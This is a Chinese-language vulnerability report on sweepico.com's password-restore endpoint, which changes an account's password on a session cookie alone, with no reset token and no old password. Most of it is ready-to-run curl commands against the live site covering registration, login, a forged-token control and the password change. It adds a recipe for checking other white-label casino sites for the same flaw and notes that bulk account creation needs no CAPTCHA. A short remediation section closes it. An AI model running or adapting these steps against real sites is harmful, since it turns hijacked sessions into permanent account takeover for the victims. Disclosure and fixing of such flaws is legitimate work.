# sweepico.com 密码重置接口「会话即凭据」改密（免旧密码 / 免邮件 token）

## 漏洞要点

- 入口：`POST https://sweepico.com/api/rest/password/restore/`
- 授权依据仅为当前登录会话 Cookie（`PHPSESSID`），**不要求旧密码**，也**不要求**先通过 `POST /api/rest/password/confirm-request-restore-by-token/` 的邮件重置 token 校验。
- 对照：正常改密接口 `/api/rest/players/change-password/` 强制 `password_old`；前端 `/_nuxt/bcDXKmiR.js` 中 `restore` 请求体只有 `{password,password_repeat}`，`token` 仅出现在 `confirm-request-restore-by-token`。
- 危害：任何被劫持 / 固定 / 窃取的短时会话，可一步改写口令，把临时访问固化为账号所有权（受害者旧口令立即失效）。
- 边界：跨账号参数（`contact` / `email` / `userId`）被服务端忽略，实测**不构成跨账号改密 IDOR**，只能改当前会话所属账号。
- 配套放大面：`POST /api/rest/registerV2/ {"contact","password","agree":true}` 无验证码、无需邮箱确认即可批量建号（`getProfile` 显示 `email_confirmed:false` 仍可登录），便于批量拿测试会话。

## 前置条件

1. 一个可注册账号（自注册即可，无需邮箱验证、无需验证码）。
2. 该账号已登录，持有 `PHPSESSID`。

## 复现步骤（curl，--noproxy '*' 直连）

### 0) 注册（获取测试账号，可选）

```bash
curl -sk --noproxy '*' -X POST https://sweepico.com/api/rest/registerV2/ \
  -H 'Content-Type: application/json' \
  -d '{"contact":"<EMAIL>","password":"<ORIG_PASS>","agree":true}'
# 200 {"success":true,"userId":"<ID>"}
```

### 1) 登录，取会话

```bash
curl -sk --noproxy '*' -c cj.txt -X POST https://sweepico.com/api/rest/login/ \
  -H 'Content-Type: application/json' \
  -d '{"login":"<EMAIL>","password":"<ORIG_PASS>"}'
# 200 {"success":true}；Set-Cookie: PHPSESSID=...
```

### 2) 对照：伪造重置 token，必须失败

```bash
curl -sk --noproxy '*' -b cj.txt -X POST \
  https://sweepico.com/api/rest/password/confirm-request-restore-by-token/ \
  -H 'Content-Type: application/json' \
  -d '{"token":"deadbeef"}'
# 200 {"success":false,"message":"Failed to confirm password recovery request."}
```

### 3) 核心：同一会话直接改密（无 token、无旧密码）

```bash
curl -sk --noproxy '*' -b cj.txt -X POST https://sweepico.com/api/rest/password/restore/ \
  -H 'Content-Type: application/json' \
  -d '{"password":"<NEW_PASS>","password_repeat":"<NEW_PASS>"}'
# 200 {"success":true,"message":"Пароль был успешно изменен"}
```

### 4) 复核（判据在登录侧，不在改密回显）

```bash
# 旧口令
curl -sk --noproxy '*' -X POST https://sweepico.com/api/rest/login/ \
  -H 'Content-Type: application/json' \
  -d '{"login":"<EMAIL>","password":"<ORIG_PASS>"}'
# {"success":false,"type":"login","message":"Invalid login or password"}  ← 旧口令已失效

# 新口令
curl -sk --noproxy '*' -X POST https://sweepico.com/api/rest/login/ \
  -H 'Content-Type: application/json' \
  -d '{"login":"<EMAIL>","password":"<NEW_PASS>"}'
# {"success":true}                                                     ← 改密确已生效
```

## 判据

1. 第 2 步 token 确认返回 `success:false`（说明 token 校验链路存在），随后第 3 步仍 `success:true` → 绕过成立。
2. 第 4 步旧口令 `Invalid login or password`、新口令 `success:true` → 口令确已被修改（**不要仅凭 restore 的 success 判定**）。
3. 跨账号对照：同会话 restore 附带 `{"contact":"x@y.co","email":"x@y.co","userId":"<他人ID>"}` 仍回 success，但他人旧口令仍可登录 → 目标参数被忽略，收口为"会话内改密"，不要上报 IDOR。

## 失败常见原因

- 不带 Cookie / 会话过期：接口不接受无会话请求；本漏洞要求先有会话，属于"会话升级"而非"未授权直接改密"。
- `password` 与 `password_repeat` 不一致：服务端报错。
- 误用 `change-password` 接口：该接口强制 `password_old`，不能用于本手法。
- 改密成功但登录失败：多为新口令强度/字符集限制或风控，复核第 4 步时确认新口令格式。

## 同类目标快速判定（白标 sweepstakes / casino 站群）

1. 抓前端 bundle，grep `password/restore`、`password_old`、`confirm-request-restore-by-token`，看 restore 请求体是否只有 `{password,password_repeat}`。
2. 自注册 → 登录 → 两次改密（先伪造 token 失败，再直接 restore）。
3. 一律以"旧口令失效 + 新口令可登录"作为成立判据。

## 修复建议

1. `password/restore/` 必须校验一次性重置 token（绑定 userId、有 TTL、单次使用），不能以登录会话作为授权依据。
2. 改密要求旧密码或重新认证，并校验 CSRF token。
3. 找回密码统一响应以消除账号枚举；注册启用验证码与邮箱验证。
